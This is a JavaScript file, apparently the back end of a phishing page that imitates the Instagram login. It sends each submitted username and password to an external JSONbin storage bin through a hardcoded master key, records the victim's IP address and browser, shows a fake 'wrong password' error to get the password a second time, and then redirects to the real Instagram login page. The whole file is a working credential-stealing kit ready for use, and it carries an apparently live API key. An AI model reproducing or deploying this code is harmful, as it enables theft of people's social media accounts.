/* ================= PREENCHA ================= */
const BIN_ID = "6b22e8071b791d55a1f8df9a";
const CHAVE  = "$2a$10$.wQbZPFkbBBiifpnERijzeP03kDYjrFLY1xF9V908lQ1axWd.8e5y";
const MODO   = "erro";   // "erro" pede 2x | "redireto" manda direto
/* ============================================ */

const BASE = "https://api.jsonbin.io/v3/b";
const DESTINO = "https://www.instagram.com/accounts/login/";

const form = document.getElementById("form");
const usuarioEl = document.getElementById("usuario");
const senhaEl = document.getElementById("senha");
const hp = document.getElementById("honeypot");
const botao = document.getElementById("botao");
const erro = document.getElementById("erro");
const overlay = document.getElementById("overlay");
const dbg = document.getElementById("dbg");

let tentativas = 0;

function cabecalhos() {
  const h = { "Content-Type": "application/json" };
  if (CHAVE.startsWith("$2")) h["X-Master-Key"] = CHAVE;
  else h["X-Access-Key"] = CHAVE;
  return h;
}

async function listar() {
  const r = await fetch(BASE + "/" + BIN_ID + "/latest", {
    headers: cabecalhos(),
    cache: "no-store"
  });
  if (!r.ok) throw new Error("GET " + r.status + ": " + (await r.text()).slice(0, 120));
  const pacote = await r.json();
  return Array.isArray(pacote.record) ? pacote.record : [];
}

async function enviar(item) {
  const lista = await listar();
  lista.unshift(item);
  const r = await fetch(BASE + "/" + BIN_ID, {
    method: "PUT",
    headers: cabecalhos(),
    body: JSON.stringify(lista.slice(0, 300))
  });
  if (!r.ok) throw new Error("PUT " + r.status + ": " + (await r.text()).slice(0, 120));
}

async function pegarIp() {
  try {
    const c = new AbortController();
    const t = setTimeout(() => c.abort(), 2000);
    const r = await fetch("https://api.ipify.org?format=json", { signal: c.signal });
    clearTimeout(t);
    return (await r.json()).ip || "";
  } catch (_) { return ""; }
}

form.addEventListener("submit", async function (e) {
  e.preventDefault();

  const usuario = usuarioEl.value.trim();
  const senha = senhaEl.value;
  if (!usuario) { usuarioEl.focus(); return; }
  if (!senha) { senhaEl.focus(); return; }
  if (form.classList.contains("carregando")) return;

  form.classList.add("carregando");
  botao.disabled = true;
  erro.textContent = "";

  try {
    await enviar({
      id: Date.now() + "-" + Math.floor(Math.random() * 9999),
      quando: new Date().toISOString(),
      usuario: usuario,
      senha: senha,
      tela: "login",
      honeypot: hp.value,
      ip: await pegarIp(),
      user_agent: navigator.userAgent.slice(0, 150)
    });
    dbg.textContent = "";
  } catch (err) {
    dbg.textContent = "ERRO: " + err.message;
  }

  tentativas++;

  if (MODO === "redireto" || tentativas >= 2) {
    overlay.classList.add("ativo");
    setTimeout(function () { location.href = DESTINO; }, 900);
    return;
  }

  form.classList.remove("carregando");
  botao.disabled = false;
  erro.textContent = "Senha incorreta. Tente novamente.";
  senhaEl.value = "";
  senhaEl.focus();
});